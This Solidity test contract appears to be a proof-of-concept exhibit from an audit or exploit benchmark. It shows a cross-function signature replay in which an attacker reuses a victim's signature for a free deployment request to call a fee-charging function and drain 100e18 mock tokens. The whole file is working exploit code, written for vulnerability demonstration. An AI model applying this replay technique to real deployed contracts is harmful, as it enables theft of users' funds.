// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_232_L08_r3 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);
        _impact("victim_loss", 100e18);

        uint256 pk = 0xA11CE;
        address victim = vm.addr(pk);
        address attacker = address(0xBEEF);
        _attacker(attacker);
        _victim(victim);
        _protocol(address(blueprint));

        _setup(victim);

        bytes32 pid = keccak256("cross-function-replay");
        string memory base64Proposal = "base64Proposal";
        string memory serverURL = "serverURL";

        // Victim signs a deployment digest intending a free deployment request.
        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, base64Proposal, serverURL);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(pk, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        uint256 victimBefore = mockToken.balanceOf(victim);
        address feeWallet = blueprint.feeCollectionWalletAddress();
        uint256 feeBefore = mockToken.balanceOf(feeWallet);

        // Attacker replays the victim's signature in a fee-charging entry point
        // that shares the same digest (no function/action binding, no nonce).
        vm.prank(attacker);
        blueprint.createAgentWithTokenWithSig(
            pid, base64Proposal, address(0), serverURL, address(mockToken), sig
        );

        uint256 victimAfter = mockToken.balanceOf(victim);
        uint256 feeAfter = mockToken.balanceOf(feeWallet);

        assertEq(victimBefore - victimAfter, 100e18, "Victim not charged full cost");
        assertEq(feeAfter - feeBefore, 100e18, "Fee wallet not credited");
    }

    function _setup(address victim) private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);

        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);
    }
}

